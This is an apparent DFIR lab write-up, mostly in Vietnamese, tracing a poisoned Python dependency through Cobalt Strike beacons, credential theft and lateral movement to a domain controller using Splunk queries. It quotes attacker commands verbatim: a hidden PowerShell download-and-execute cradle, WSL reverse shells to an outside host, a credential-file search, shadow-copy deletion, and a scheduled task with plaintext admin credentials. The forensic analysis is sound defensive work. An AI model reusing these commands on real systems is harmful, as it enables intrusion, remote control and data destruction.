# Poisoned PyTorch Lab

## Tình huống

On 2 February 2026 (UTC), a developer at unucorb executed a model training script from Visual Studio Code on PC01 as part of an internal AI/ML project. Unbeknownst to the user, a trusted third-party Python dependency within the project had been tampered with, resulting in silent code execution and the establishment of remote access on the workstation.
Your objective is to analyze the provided SIEM telemetry and host-based artifacts to reconstruct the end-to-end intrusion timeline, determine how initial access was achieved, track attacker activity across the domain, and identify pre-encryption behavior and ransomware impact used to maximize damage.

## Thông tin môi trường

| Host | IP |
|---|---|
| BACKUP-SERVER-0 | 10.10.11.237 |
| DC01 | 10.10.11.59 |
| FILE-SERVER-01 | 10.10.11.110 |
| PC01 | 10.10.11.92 |
| PC02 | 10.10.11.108 |

- **Domain:** `unucorb.local`
- **Log sources:**
  - Windows Event Log (`index=main`)
  - Suricata (`index=suricata`)

## Điều tra

### 1. Initial Access — Supply-Chain Compromise qua Dependency Python độc hại

#### 1.1. Phát hiện thực thi mã độc từ script huấn luyện

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host IN (PC01, PC02) earliest="2/2/2026:00:00:00" EventCode=1 "python"
| table _time host user IntegrityLevel LogonId process_id CommandLine parent_process_id ParentCommandLine
| sort _time
```

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host IN (PC01, PC02) earliest="2/2/2026:01:00:00" latest="2/2/2026:01:20:00" EventCode=1
| table _time host user IntegrityLevel LogonId process_id CommandLine parent_process_id ParentCommandLine
| sort _time
```

![](images/image1.png)
![](images/image2.png)

Vào **2026-02-02 01:17:00**, trên host **PC01**, user **michelvic** chạy script `C:\Users\michelvic\torch-inference-stack\training\train.py` bằng Python 3.12 từ terminal tích hợp PowerShell của VS Code. Chỉ **một giây sau**, process Python này sinh ra một process con PowerShell (**PID 13848**) với CommandLine:

```
powershell.exe -NoProfile -WindowStyle Hidden -Command "IEX ((new-object net.webclient).downloadstring('http://54.93.78.216:80/a'))"
```

Process PowerShell này tải 1 ps script từ URL `http://54.93.78.216:80/a` rồi thực thi trực tiếp trong bộ nhớ thông qua cmdlet `IEX` (Invoke-Expression). Đồng thời, thiết lập cờ `-WindowStyle Hidden` nhằm ẩn cửa sổ thực thi, và cờ `-NoProfile` nhằm bỏ qua việc nạp profile của user nhằm tránh bị ảnh hưởng tới quá trình thực thi.

Ngay sau đó, vào **2026-02-02 01:18:10**, một process PowerShell thứ hai (**PID 12480**) với CommandLine tương tự được sinh ra từ subprocess của extension **Jedi Language Server** (phiên bản 3.12.9). Trong đó, Jedi Language Server là một Language Server cho Python sử dụng giao thức LSP (Language Server Protocol) qua JSON-RPC và thư viện phân tích mã tĩnh Jedi để cung cấp các tính năng như autocomplete và code navigation cho VS Code.

Nhiều khả năng cùng một dependency độc hại đã được nạp bởi cả script `train.py` lẫn môi trường Jedi Language Server, dẫn đến việc câu lệnh PowerShell độc hại được thực thi **hai lần** ở hai thời điểm gần nhau. Cả hai process powershell này đều chạy dưới danh tính user **michelvic** với đặc quyền thông thường (**Integrity Level = Medium**) và thuộc phiên logon `0x9765b4`.

#### 1.2. Phiên logon của user michelvic

```spl
index=main host=PC01 EventCode IN (4624, 4672, 4627) latest="2/2/2026:01:20:00" 0x9765b4
```

![](images/image3.png)

Không ghi nhận event nào liên quan đến phiên logon `0x9765b4` của user này.

#### 1.3. Nội dung script PowerShell "a" được tải từ C2

```spl
index=main host=PC01 earliest="2/2/2026:01:18:10" latest="2/2/2026:01:19:00" EventCode=4104
| sort _time EventRecordID
```

![](images/image4.png)

Event ID 4104 (Script Block Logging) ghi lại nội dung script PowerShell mà C2 trả về.

### 2. Command & Control — Beacon hoạt động trên PC01

#### 2.1. Process PowerShell (PID 13848) — khởi chạy vào 2026-02-02 01:17:01

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:17:00" {c73af8d8-fb0d-697f-f002-000000005600}
| stats count by EventCode
```

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:17:00" {c73af8d8-fb0d-697f-f002-000000005600} EventCode=3
| table _time process_exec process_id DestinationIp DestinationPort
| sort _time
```

![](images/image5.png)
![](images/image6.png)

Chỉ ghi nhận process PowerShell (PID 13848) thực hiện các kết nối tới IP external **54.93.78.216** trên **port 80** tại các thời điểm cách nhau khoảng thời gian rất lớn, cho thấy attacker duy trì hoạt động trong hệ thống trong thời gian dài.

#### 2.2. Process PowerShell (PID 12480) — khởi chạy vào 2026-02-02 01:18:10

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:17:00" {c73af8d8-fb52-697f-fd02-000000005600}
| stats count by EventCode
```

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:17:00" {c73af8d8-fb52-697f-fd02-000000005600} EventCode=3
| stats min(_time) as Start max(_time) as End count by process_exec process_id DestinationIp DestinationPort
| eval RequestPerSec=count/(End-Start), Start=strftime(Start, "%Y-%m-%d %H:%M:%S"), End=strftime(End, "%Y-%m-%d %H:%M:%S")
| table Start End RequestPerSec process_exec process_id DestinationIp DestinationPort
```

![](images/image7.png)
![](images/image8.png)

Sysmon Event ID 3 ghi nhận process PowerShell (**PID 12480**) duy trì beaconing trung bình khoảng **1,14 kết nối/giây** tới C2 server `54.93.78.216:80` trong khoảng thời gian từ **2026-02-02 01:18:20** đến **2026-02-02 03:29:07** — nhiều khả năng để polling nhận lệnh từ C2 và thông báo rằng beacon vẫn hoạt động.

#### 2.3. Các lệnh Discovery nhận từ C2

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:17:00" {c73af8d8-fb52-697f-fd02-000000005600} EventCode=1
| table _time user IntegrityLevel process_id CommandLine parent_process_id parent_process_path
| sort _time EventRecordID
```

![](images/image9.png)

Beacon nhận và thực thi các lệnh sau từ C2 server (tất cả đều chạy dưới danh tính **michelvic** với **Integrity Level = Medium**):

| Thời gian (UTC) | Lệnh | Mục đích |
|---|---|---|
| 01:24:24 | `cmd.exe /C systeminfo` | Kiểm tra thông tin hệ thống |
| 01:24:48 | `cmd.exe /C hostname` | Kiểm tra tên máy |
| 01:25:12 | `Get-HotFix \| Select HotFixID, Description, InstalledOn` | Liệt kê các bản vá đã cài đặt — nhắm tới việc khai thác lỗ hổng chưa vá để leo thang đặc quyền |
| 01:25:34 | `Get-CimInstance Win32_LogicalDisk` | Kiểm tra thông tin ổ đĩa logic qua CIM |
| 01:26:18 | `cmd.exe /C whoami` | Xác định username hiện tại |
| 01:26:52 | `cmd.exe /C whoami /priv` | Kiểm tra các Privilege được gán |
| 01:27:21 | `cmd.exe /C whoami /groups` | Liệt kê các nhóm mà user hiện tại là thành viên |
| 01:27:55 | `cmd.exe /C net users` | Liệt kê toàn bộ user cục bộ |
| 01:28:18 | `cmd.exe /C net user user1shell net user shell net user Administrator` | Kiểm tra thông tin 3 user: user1shell, shell, Administrator |
| 01:28:25 | `cmd.exe /C net localgroup` | Liệt kê toàn bộ nhóm cục bộ |
| 01:28:35 | `cmd.exe /C net localgroup administrators` | Liệt kê thành viên nhóm Administrators |
| 01:28:58 | `cmd.exe /C net group /domain` | Liệt kê các nhóm Domain |
| 01:29:37 | `cmd.exe /C net group /domain RDP Users` | Liệt kê thành viên nhóm Domain "RDP Users" |
| 01:31:16 | `Get-LocalUser \| ft Name,Enabled,LastLogon` | Liệt kê user cục bộ cùng tên, trạng thái kích hoạt và thời gian đăng nhập cuối |
| 01:31:44 | `Get-ChildItem C:\Users -Force \| select Name` | Liệt kê user profile có trong thư mục C:\Users— xác định account đã từng đăng nhập |
| 01:33:24 | `ipconfig /all` | Kiểm tra toàn bộ interface mạng |
| 01:34:18 | `arp -a` | Hiển thị bảng ARP (ánh xạ MAC → IP) |
| 01:34:46 | `netstat -ano` | Hiển thị kết nối mạng active, port đang mở và PID tương ứng |
| 01:35:08 | `netstat -ano` | Thực thi lại lệnh trên |
| 01:35:18 | `route print` | Hiển thị bảng route |

#### 2.4. Drop và thực thi script troublshoot.ps1

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:17:00" {c73af8d8-fb52-697f-fd02-000000005600} EventCode=11
| table _time TargetFilename
```

![](images/image10.png)

Beacon drop script `troublshoot.ps1` vào thư mục `C:\Users\michelvic\AppData\Local\`.

| Thời gian (UTC) | Lệnh (decoded) | Kết quả |
|---|---|---|
| 01:37:58 | `.\"c:\Users\michelvic\AppData\Local\troublshoot.ps1"` | **Thất bại** — thừa tiền tố `.\` trước đường dẫn tuyệt đối |
| 01:39:25 | `.\"c:\Users\michelvic\AppData\Local\troublshoot.ps1"` | **Thất bại** — lỗi tương tự |

```spl
index=main host=PC01 earliest="2/2/2026:01:37:58" latest="2/2/2026:01:40:00" EventCode=4103
| sort _time EventRecordID
```

![](images/image11.png)

Event ID 4103 (Module Logging) xác nhận cả hai lần thực thi đều thất bại do thừa tiền tố `.\` trước đường dẫn tuyệt đối, khiến Windows tìm script trong thư mục làm việc hiện tại thay vì đường dẫn chỉ định.

#### 2.5. Tiếp tục Discovery qua beacon PowerShell

| Thời gian (UTC) | Lệnh (decoded) | Mục đích |
|---|---|---|
| 01:43:45 | `nltest /domain_trusts` | Liệt kê các domain có quan hệ trust trực tiếp |
| 01:43:53 | `nltest /domain_trusts /all_trusts` | Liệt kê cả domain gián tiếp trong chuỗi trust (transitive trust) |
| 01:44:12 | `cmd.exe /C sc query windefend` | Kiểm tra trạng thái dịch vụ Windows Defender |
| 01:44:19 | `cmd.exe /C sc queryex type= service` | Liệt kê toàn bộ service đang chạy kèm PID |
| 01:45:16 | `cmd.exe /C netsh advfirewall firewall dump` | Trích xuất toàn bộ rule firewall |
| 01:45:26 | `cmd.exe /C netsh firewall show state` | Xem trạng thái firewall và port đang mở |
| 01:45:32 | `cmd.exe /C netsh firewall show config` | Hiển thị cấu hình từng firewall profile |

### 3. Execution — Drop Cobalt Strike Beacon DLL

#### 3.1. Drop payload updlate.dll

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:17:00" {c73af8d8-fb52-697f-fd02-000000005600} EventCode=29
| table _time process_id process_path TargetFilename Hashes
```

![](images/image12.png)

Beacon drop payload `updlate.dll` vào thư mục `C:\Users\michelvic\AppData\Roaming\`.

| Thuật toán | Hash |
|---|---|
| SHA1 | `B764C031E826B97D557F63CE92C027D66A27443D` |
| MD5 | `40F93787D303C4A9EEA5C8340B6472C2` |
| SHA256 | `0829B7E5ABE2BAA6D7D001D4B69221D273D377C5E359E7A9C44F4D7A8EB214A0` |
| IMPHASH | `F73CB1B8999C7E79C50459B8E1F144F0` |

VirusTotal không trả về kết quả cho file này:

![](images/image13.png)

#### 3.2. Thực thi DLL qua rundll32.exe

Vào **01:47:33**, attacker lạm dụng binary hợp lệ `rundll32.exe` để nạp `updlate.dll` và thực thi hàm export `StartW`:

```
cmd.exe /C rundll32.exe C:\Users\michelvic\AppData\Roaming\updlate.dll, StartW
```

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:47:33" latest="2/2/2026:01:48:00" EventCode=1 CommandLine=*updlate.dll*
| table _time user IntegrityLevel process_id process_guid CommandLine parent_process_id parent_process_path
| sort _time EventRecordID
```

![](images/image14.png)

Process `rundll32.exe` sinh ra với **PID 16992** và `process_guid = {c73af8d8-0236-6980-7f04-000000005600}`.

### 4. Persistence — Run Key

#### 4.1. Thiết lập Run Key "Updater"

Vào **01:48:32**, attacker gửi lệnh cho PowerShell beacon nhằm thiết lập persistence bằng cách thêm một value vào Registry Run Key dưới hive `HKCU`:

```powershell
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" `
                 -Name "Updater" `
                 -Value 'rundll32.exe "C:\Users\michelvic\AppData\Roaming\updlate.dll",StartW'
```

Value được đặt tên **"Updater"** nhằm giả mạo một trình cập nhật tự động hợp lệ. Run Key này chỉ thực thi khi user **michelvic** đăng nhập.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:48:32" latest="2/2/2026:01:49:00" EventCode=13
| table _time User registry_path registry_key_name registry_value_name RuleName
| sort _time
```

![](images/image15.png)

Sysmon Event ID 13 (Registry Value Set) xác nhận key **Updater** đã được tạo thành công.

#### 4.2. Kiểm tra persistence được kích hoạt

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:17:00" CommandLine=*updlate.dll* EventCode=1
| table _time user IntegrityLevel process_id CommandLine parent_process_id parent_process_path
| sort _time EventRecordID
```

```spl
index=main host=PC01 earliest="2/2/2026:01:17:00" EventCode=4688
```

![](images/image16.png)
![](images/image17.png)

Chưa ghi nhận persistence Run Key được kích hoạt sau đó.

#### 4.3. Windows Defender phát hiện và xóa Run Key

```spl
source="WinEventLog:Microsoft-Windows-Windows Defender/Operational" ("system recovery.exe" OR "updlate.dll") EventCode=1116
| table _time host Name, Threat_Name, Severity_Name, Category_Name, Path, Detection_ID, Detection_Time, Process_Name
| sort _time
```

![](images/image18.png)

Event ID 1116 ghi nhận **Windows Defender** đã phát hiện payload `updlate.dll` và Run Key "Updater". Defender xác định mối đe dọa này là một **64-bit backdoor thuộc bộ công cụ Cobalt Strike**.

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="02/02/2026:01:00:00" EventCode IN (12,13,14) "Updater"
| table _time EventCode Image TargetObject action RuleName
| sort _time
```

![](images/image19.png)

Vào **2026-02-02 04:03:33**, Sysmon Event ID 12 ghi nhận **MsMpEng.exe** (Windows Defender) đã xóa thành công Run Key "Updater", ngăn chặn persistence chạy DLL `updlate.dll`.

Tuy nhiên, Windows Defender **không** phát hiện ransomware `system recovery.exe` được triển khai sau đó (từ khoảng 4h trở đi).

### 5. Cobalt Strike Beacon — Process rundll32.exe (PID 16992)

#### 5.1. Beaconing tới C2 Server

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:47:00" {c73af8d8-0236-6980-7f04-000000005600}
| stats count by EventCode
```

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:47:00" process_id=16992 {c73af8d8-0236-6980-7f04-000000005600} EventCode=3
| stats min(_time) as Start max(_time) as End count by process_exec process_id DestinationIp DestinationPort
| eval RequestRate=count/((End-Start)/(60*5)), Start=strftime(Start, "%Y-%m-%d %H:%M:%S"), End=strftime(End, "%Y-%m-%d %H:%M:%S")
| table Start End RequestRate process_exec count process_id DestinationIp DestinationPort
```

![](images/image20.png)
![](images/image21.png)

Process `rundll32.exe` (**PID 16992**) duy trì beaconing tới cùng C2 server `54.93.78.216:80` như payload PowerShell trước đó.

#### 5.2. Named Pipe — Dấu hiệu Cobalt Strike

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:47:00" process_id=16992 {c73af8d8-0236-6980-7f04-000000005600} EventCode IN (17, 18)
| table _time process_exec process_id EventDescription PipeName RuleName
```

![](images/image22.png)

Ngay sau khi khởi chạy, process này tạo và kết nối tới pipe `MSSE-8557-server`. Pipe có dạng **MSSE-xxxx-server** là named pipe mặc định của **Cobalt Strike beacon**, điều này cho thấy rằng attacker đã drop một Cobalt Strike Beacon lên hệ thống.

#### 5.3. Các lệnh thực thi từ Beacon (PID 16992)

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:47:00" parent_process_id=16992 {c73af8d8-0236-6980-7f04-000000005600} EventCode=1
| table _time user IntegrityLevel process_id CommandLine parent_process_id parent_process_path
| sort _time EventRecordID
```

![](images/image23.png)

Beacon nhận và thực thi các lệnh sau (tất cả chạy dưới danh tính user **michelvic** với **Integrity Level = Medium**):

| Thời gian (UTC) | Lệnh (decoded) | Mục đích |
|---|---|---|
| 01:50:35 | `Get-Process` | Liệt kê process đang chạy |
| 01:51:13 | `Get-Process \| Sort-Object WorkingSet -Descending` | Sắp xếp process theo RAM vật lý giảm dần |
| 01:51:48 | `Get-Process wsl` | Kiểm tra xem subsystem WSL có đang hoạt động không |
| 01:52:22 | `Get-Service` | Liệt kê toàn bộ service |
| 01:53:00 | `Get-Service \| Where-Object {$_.Status -eq "Running"}` | Liệt kê service đang chạy |
| 01:53:37 | `Get-Service -Name wsl` | Lấy thông tin service WSL |
| 01:54:13 | `Get-CimInstance Win32_Service \| Select-Object Name, State, StartMode, PathName` | Liệt kê service qua CIM |
| 01:54:53 | `where /R c:\windows bash.exe` | Tìm tệp thực thi `bash.exe` |
| 01:55:03 | `where /R c:\windows wsl.exe` | Tìm tệp thực thi `wsl.exe` |
| 01:55:43 | `wsl whoami` | Xác định user hiện tại trong WSL |
| 01:56:47 | `wsl -u root` | Khởi chạy phiên WSL dưới danh tính root, tuy nhiên, nhiều khả năng do beacon không duy trì được tương tác với wsl shell nhằm cho phép nhập lệnh nên sau đó attacker chuyển sang dùng sudo |
| 01:58:58 | `wsl whoami` | Kiểm tra xem đã elevate lên root chưa |
| 01:59:28 | `wsl.exe cat ~/.bash_history` | Kiểm tra lịch sử lệnh trong WSL (có thể chứa credentials) |
| 01:59:59 | `wsl sudo whoami` | Thử chạy dưới quyền root với sudo — thất bại do beacon không duy trì phiên tương tác để nhập root password |
| 02:01:39 | `wsl sudo sh -i >& /dev/udp/18.197.226.152/4242 0>&1` | Thử thiết lập Bash UDP reverse shell tới `18.197.226.152:4242` |
| 02:02:09 | `wsl sh -i >& /dev/udp/18.197.226.152/4242` | Bỏ sudo và thử lại |
| 02:02:09 | `wsl sh -i >& /dev/udp/18.197.226.152/4242 0>&1` | Thêm `0>&1` và thử lần thứ 3 |

Việc attacker thực thi các lệnh gián tiếp qua wsl có thể để nhằm bypass các hạn chế bảo mật giới hạn việc sử dụng các trình thông dịch dòng lệnh. 

#### 5.4. Credential Access — Tìm tệp Unattend/Sysprep

Vào **02:02:39**, attacker tìm kiếm các tệp cấu hình tự động triển khai Windows mà có thể chứa credentials với lệnh:

```powershell
"C:\unattend.xml", "C:\Windows\Panther\Unattend.xml", "C:\Windows\Panther\Unattend\Unattend.xml",
"C:\Windows\System32\sysprep.inf", "C:\Windows\System32\sysprep\sysprep.xml"
| Where-Object { Test-Path $_ } | ForEach-Object { Get-Item $_ }
```

```spl
index=main host=PC01 earliest="2/2/2026:02:02:39" latest="2/2/2026:02:03:39" EventCode=4103
| sort _time EventRecordID
```

![](images/image24.png)

PowerShell Event ID 4103 cho biết chỉ duy nhất tệp `C:\Windows\Panther\Unattend.xml` tồn tại trên hệ thống.

Các tệp `Unattend.xml` và `sysprep.inf` là công cụ tự động triển khai Windows, thường chứa credentials dạng plaintext để xác thực trong quá trình cài đặt. Attacker đã tìm thấy `Unattend.xml` và nhiều khả năng đã lấy được credentials domain admin `domain.admin:aduserad@26` từ đây để sử dụng trong lệnh tạo Scheduled Task sau đó.

#### 5.5. Drop và thực thi các payload bổ sung

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host=PC01 earliest="2/2/2026:01:47:00" process_id=16992 {c73af8d8-0236-6980-7f04-000000005600} EventCode=11
| table _time process_id process_exec TargetFilename
| sort _time
```

![](images/image25.png)

Beacon drop 3 payload `.ps1` lên hệ thống.

| Thời gian (UTC) | Lệnh (decoded) | Kết quả |
|---|---|---|
| 02:10:15 | `.\"c:\Users\michelvic\AppData\Roaming\troubelshoot.ps1"` | **Thất bại** — thừa tiền tố `.\` |
| 02:12:50 | `.\"c:\Users\michelvic\AppData\Roaming\troubleshoot.ps1"` | **Thất bại** — lỗi tương tự |

```spl
index=main host=PC01 earliest="2/2/2026:02:12:50" latest="2/2/2026:02:14:00" EventCode=4103
| sort _time EventRecordID
```

![](images/image26.png)

Cả hai lần thực thi đều thất bại do cùng lỗi thừa tiền tố `.\`.

#### 5.6. Thất bại khi tạo Scheduled Task

Attacker tiếp tục cố gắng thiết lập persistence bổ sung bằng Scheduled Task:

| Thời gian (UTC) | Lệnh (decoded) | Kết quả |
|---|---|---|
| 02:13:24 | `$action = New-ScheduledTaskAction -Execute "rundll32.exe" -Argument '"C:\Users\michelvic\AppData\Roaming\updlate.dll",StartW'` | Tạo biến $action gán cho 1 task action mà thực thi updlate.dll qua rundll32.exe  |
| 02:14:01 | `Register-ScheduledTask -TaskName "Chroom Updates" -Action $action -User "DOMAIN\domain.admin" -Password "aduserad@26" -RunLevel Highest -Force` | Đăng ký task giả mạo "Chrome update" với biến $action vừa tạo |
| 02:15:11 | `Start-ScheduledTask -TaskName "Chroom Updates"` | Chạy task ngay lập tức |

Lệnh tạo Scheduled Task chứa credentials của user domain.admin ở dạng **plaintext**: `domain.admin:aduserad@26`. Điều này cho thấy attacker đã thành công chiếm được credentials — nhiều khả năng lấy từ tệp `Unattend.xml` mà attacker tìm thấy trước đó.

```spl
index=main host=PC01 earliest="2/2/2026:02:14:00" latest="2/2/2026:02:15:00" EventCode=4103
| sort _time
```

```spl
index=main host=PC01 earliest="2/2/2026:02:15:11" latest="2/2/2026:02:15:20" EventCode=4103
| sort _time
```

![](images/image27.png)
![](images/image28.png)

PowerShell Event ID 4103 cho biết lệnh tạo Scheduled Task **thất bại** do biến `$action = null`. Nguyên nhân có thể là do beacon sinh ra một process mới cho mỗi lệnh, nên biến `$action` được tạo trong phiên PowerShell trước đã biến mất khi phiên kết thúc. Phiên PowerShell tiếp theo sử dụng biến `$action` nhưng chưa được định nghĩa, dẫn đến giá trị `null`. Xác nhận attacker **không thành công** tạo Scheduled Task. Chỉ còn persistence Run Key đã bị Windows Defender xóa.

### 6. Lateral Movement — RDP tới DC01

#### 6.1. Phát hiện phiên RDP tới DC01

```spl
index=main source=WinEventLog:Security earliest="2/2/2026:02:02:00" EventCode=4624 TargetUserName="domain.admin"
| eval ElevatedToken=if(ElevatedToken=="%%1842", "yes", "no")
| table _time host TargetUserName, TargetDomainName, TargetLogonId, TargetLinkedLogonId, LogonType, Source_Workstation, IpAddress, AuthenticationPackageName, ElevatedToken
| sort _time EventRecordID
```

![](images/image29.png)

Ghi nhận liên tiếp **3 phiên RDP** vào **DC01** sử dụng credentials của `domain.admin` (đánh cắp từ tệp `Unattend.xml`):

| # | Thời gian (UTC) | Nguồn IP |
|---|---|---|
| 1 | 2026-02-02 03:01:05 | 10.10.6.81 |
| 2 | 2026-02-02 03:12:38 | 10.10.6.81 |
| 3 | 2026-02-02 03:19:56 | 10.10.6.81 |

Tất cả đều bắt nguồn từ IP **10.10.6.81**, việc điều tra hoạt động process sau đó xác nhận đây là các phiên RDP từ attacker.

#### 6.2. Phiên RDP thứ 1 — 2026-02-02 03:01:09

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="DC01" earliest="2/2/2026:03:01:05" EventCode=1 user=SYSTEM
| table _time host user IntegrityLevel LogonId parent_process_guid parent_process_id parent_process_exec process_guid process_id CommandLine
| sort _time EventRecordID
```

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="DC01" earliest="2/2/2026:03:01:05" EventCode=1 (0x9dd56d OR 0x9dd586)
| table _time host user IntegrityLevel LogonId parent_process_guid parent_process_id parent_process_exec process_guid process_id CommandLine
| sort _time EventRecordID
```

![](images/image30.png)
![](images/image31.png)

**Process Tree trên DC01:**

```
[5924] explorer.exe
├── [5544] cmd.exe /c "RunWallpaperSetup.cmd"                   (03:01:29, Medium)
│   └── [4116] powershell.exe -NoProfile ... Set-Wallpaper       (03:01:29, Medium)
│       └── [4556] csc.exe /noconfig ...                         (03:01:34, Medium)
├── [1112] "C:\Windows\Temp\systern.exe"                         (03:02:29, Medium)  ← Beacon #1
├── [3404] "C:\Windows\Temp\systern.exe"                         (03:03:11, Medium)  ← Beacon #2
├── [1044] taskmgr.exe /4                                        (03:03:23, Medium)
├── [3948] taskmgr.exe /4                                        (03:03:24, High)
├── [6076] taskmgr.exe /4                                        (03:04:18, High)
├── [292]  taskmgr.exe /4                                        (03:04:18, Medium)
├── [2740] notepad.exe "C:\Windows\Temp\UserScript.ps1"          (03:04:22, Medium)
├── [5264] taskmgr.exe /4                                        (03:04:46, High)
├── [4388] taskmgr.exe /4                                        (03:04:46, Medium)
├── [3588] "C:\Windows\Temp\systern.exe"                         (03:05:29, Medium)  ← Beacon #3 (hoạt động)
│   ├── [1008] whoami /priv                                      (03:07:30, Medium)
│   ├── [3344] Start-Process cmd -Verb RunAs                     (03:08:13, Medium)
│   ├── [6108] ps                                                (03:08:37, Medium)
│   ├── [1972] systeminfo                                        (03:11:14, Medium)
│   ├── [2632] netview \\DC0                                     (03:11:27, Medium)
│   ├── [2116] nltest /dclist:uucorb.local                       (03:11:41, Medium)
│   ├── [2436] whoami /groups                                    (03:11:47, Medium)
│   ├── [5968] net group "domain admins" /domain                 (03:11:54, Medium)
│   ├── [3484] Get-PSDrive -PSProvider FileSystem                (04:12:21, Medium)
│   ├── [4192] Get-Volume                                        (04:12:24, Medium)
│   ├── [3100] Get-ChildItem C:\ -Directory                      (04:12:24, Medium)
│   ├── [5616] Get-ChildItem C:\ -Directory -Recurse ...         (04:12:28, Medium)
│   ├── [5044] Get-SmbShare                                      (04:12:38, Medium)
│   ├── [5696] Get-ChildItem C:\Users                            (04:12:38, Medium)
│   ├── [4380] Get-WmiObject Win32_ShadowCopy                    (04:15:37, Medium)
│   └── [5668] Win32_ShadowCopy | ForEach { $_.Delete() }       (04:16:03, Medium)  ← Xóa VSS
├── [3020] ServerManager.exe                                     (03:13:35, High)
├── [1304] ServerManager.exe                                     (03:13:35, Medium)
└── [2020] mstsc.exe                                             (03:20:19, Medium)  ← RDP sang máy khác
```

#### 6.3. Drop Cobalt Strike Beacon — systern.exe trên DC01

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="DC01" earliest="2/2/2026:03:01:05" EventCode=11 TargetFilename=*systern.exe
| table _time Image TargetFilename
```

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="DC01" earliest="2/2/2026:03:01:05" EventCode=7 systern.exe
| table _time ImageLoaded Hashes
```

![](images/image32.png)
![](images/image33.png)

Sau khi RDP vào DC01, attacker drop binary `C:\Windows\Temp\systern.exe` vào **2026-02-02 03:02:06**, sau đó thực thi qua GUI **2 lần** lần lượt vào **03:02:29** và **03:03:11** (cách nhau khoảng 1 phút). Sau khi thực thi binary, attacker mở Task Manager với đặc quyền cao (Integrity Level = High) — nhiều khả năng do không thấy beacon kết nối ngược lại C2 server nên kiểm tra xem process có đang chạy không. Vài giây sau, vào **03:04:22**, attacker mở tệp `C:\Windows\Temp\UserScript.ps1` bằng `notepad.exe` để nhập nội dung script, tuy nhiên, điều tra sau đó chưa ghi nhận script này được thực thi. Vào **03:04:46**, attacker tiếp tục mở Task Manager kiểm tra trước khi drop một phiên bản khác của payload và thực thi lại.

**Hash của systern.exe lần 1:**

| Thuật toán | Hash |
|---|---|
| SHA1 | `03CBB0A40321CC7B1E20BA7217F9A0DEA3E234E1` |
| MD5 | `B89F09EEE7880B82E489D646B90734BA` |
| SHA256 | `B606D3E4F00D6AE1FC31910ECFB6C9ACB091F98FE345E6E6111B6FECB705386F` |
| IMPHASH | `17B461A082950FC6332228572138B80C` |

**Hash của systern.exe lần 2:**

| Thuật toán | Hash |
|---|---|
| SHA1 | `A9C6980CB415156554C4CCC8392A449784B5D256` |
| MD5 | `59C03B450CF2F7266FBD8B1A8B1B7A94` |
| SHA256 | `60D2BFE7D74921FAB568B3203AC64BC7CE3FF5933DEFB697EABAC102AD7BF6E1` |
| IMPHASH | `17B461A082950FC6332228572138B80C` |

VirusTotal không trả về kết quả cho cả hai tệp:

![](images/image34.png)
![](images/image35.png)

#### 6.4. Process systern.exe

```spl
index=main host="DC01" earliest="2/2/2026:03:01:05" EventCode=4689 ProcessName=*systern.exe
| eval ProcessId=tonumber(ProcessId, 16)
| table _time ProcessId ProcessName
```

![](images/image36.png)

Event ID 4689 cho thấy 2 process `systern.exe` ban đầu (**PID 3404** và **PID 1112**) kết thúc sau ít phút thực thi, trong khi process thứ 3 (**PID 3588**) duy trì hoạt động suốt gần **2 tiếng** và kết thúc vào **2026-02-02 04:52:33**. Có thể attacker chủ động sử dụng Task Manager để kết thúc 2 process ban đầu trước khi chuyển sang phiên bản `systern.exe` khác.

```spl
index=main host="DC01" earliest="2/2/2026:03:01:05" (0xacc84e OR 0xacc86d)
| stats count by EventCode source
```

![](images/image37.png)


### 7. Cobalt Strike Beacon trên DC01 — Process systern.exe (PID 3588)

#### 7.1. Named Pipe và Beaconing

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="DC01" earliest="2/2/2026:03:05:00" {F77947A5-1479-6980-8E04-000000009F03}
| stats count by EventCode
```

```spl
index=main source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" host="DC01" earliest="2/2/2026:03:05:00" {F77947A5-1479-6980-8E04-000000009F03} EventCode IN (17, 18)
| table _time EventDescription PipeName
```

![](images/image38.png)
![](images/image39.png)

Process tạo và kết nối tới pipe `MSSE-725-server` — một named pipe mặc định khác của Cobalt Strike beacon, xác nhận rằng attacker tiếp tục sử dụng Cobalt Strike trên DC01.

```spl
